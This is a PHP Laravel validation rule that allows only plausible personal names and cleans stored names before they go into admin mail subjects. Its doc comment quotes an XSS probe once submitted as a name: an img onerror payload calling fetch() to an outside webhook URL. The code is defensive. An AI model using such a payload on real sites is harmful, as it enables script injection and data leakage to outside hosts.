<?php

namespace App\Rules;

use Closure;
use Illuminate\Contracts\Validation\ValidationRule;
use Illuminate\Support\Str;

/**
 * A field that is supposed to hold somebody's name.
 *
 * `max:100` was the only thing standing here, which let through
 * `<img src=x onerror="fetch('https://webhook.site/…')">` as a reseller's
 * name. Blade escaped it everywhere it was displayed, so nothing executed --
 * but it still reached an admin's inbox as the subject line of a message from
 * us, with the payload's URL linkified by the mail client, and it sat in the
 * admin tables looking like markup. A name field should never have accepted
 * it in the first place.
 *
 * An allowlist, because a blocklist of dangerous characters is a list someone
 * gets to find the gap in. Letters in any script -- Bengali and Latin alike --
 * plus the marks that genuinely appear in names: spaces, hyphens, apostrophes
 * for O'Brien, full stops for "Md. Rahim", commas for a suffix.
 *
 * Deliberately not applied to anything already stored. Existing rows keep
 * whatever they have; this governs what may arrive from here on.
 */
class PersonName implements ValidationRule
{
    /**
     * Letters and marks in any script, plus the punctuation names really use.
     * \p{L} covers Bengali and Latin; \p{M} keeps combining marks attached.
     */
    private const SHAPE = "/^[\p{L}\p{M}][\p{L}\p{M}\s.,'’\-]*$/u";

    /**
     * A stored name, reduced to something safe to put in a mail subject.
     *
     * The rule above governs what may arrive from here on; this governs what
     * may leave. Rows written before the rule existed still hold whatever was
     * submitted -- including the probe that prompted all this -- and a subject
     * line built from one of those carries the payload into an admin's inbox,
     * where the mail client helpfully turns its URL into a link.
     *
     * Anything that is not a name is replaced outright rather than filtered
     * down to its surviving characters. Stripping the angle brackets out of
     * the probe left "imgsrcxonerrorfetchhttpswebhook.site" -- no longer
     * markup, but still a legible domain that a mail client will happily turn
     * into a link, which was the point of sending it. A name the rule would
     * reject is simply not reported; the body carries the full stored value,
     * escaped, for an admin who wants to see exactly what was submitted.
     */
    public static function forSubject(?string $name, int $limit = 60): string
    {
        $clean = trim(preg_replace('/\s+/u', ' ', (string) $name) ?? '');

        if (! self::isPlausible($clean)) {
            return 'an applicant';
        }

        return Str::limit($clean, $limit, '…');
    }

    /**
     * Does this read as somebody's name?
     *
     * Two conditions. The shape above, and no dot in the middle of a word --
     * because "evil.example" is made entirely of letters and a full stop, so
     * the shape alone cannot tell it from "Md. Rahim". The difference is
     * where the dot sits: an abbreviation ends with one, a hostname carries
     * one between two letters.
     */
    public static function isPlausible(string $value): bool
    {
        $value = trim($value);

        return $value !== ''
            && preg_match(self::SHAPE, $value) === 1
            && preg_match('/\.\p{L}/u', $value) !== 1;
    }

    public function validate(string $attribute, mixed $value, Closure $fail): void
    {
        if (! is_string($value)) {
            return;
        }

        $value = trim($value);

        if ($value === '') {
            return;   // `required` is a different rule's job.
        }

        // Checked separately from the shape so the message can be specific:
        // somebody whose name really does have an unusual character should
        // not be told it looks like a web address.
        if (Str::contains($value, ['<', '>', 'http://', 'https://', '://'])) {
            $fail('Please enter your name, not a web address or any markup.');

            return;
        }

        // A dot between two letters is a hostname, not an abbreviation.
        if (preg_match('/\.\p{L}/u', $value) === 1) {
            $fail('Please enter your name, not a web address or any markup.');

            return;
        }

        if (preg_match(self::SHAPE, $value) !== 1) {
            $fail('Please enter a real name — letters, spaces, hyphens and apostrophes only.');
        }
    }
}
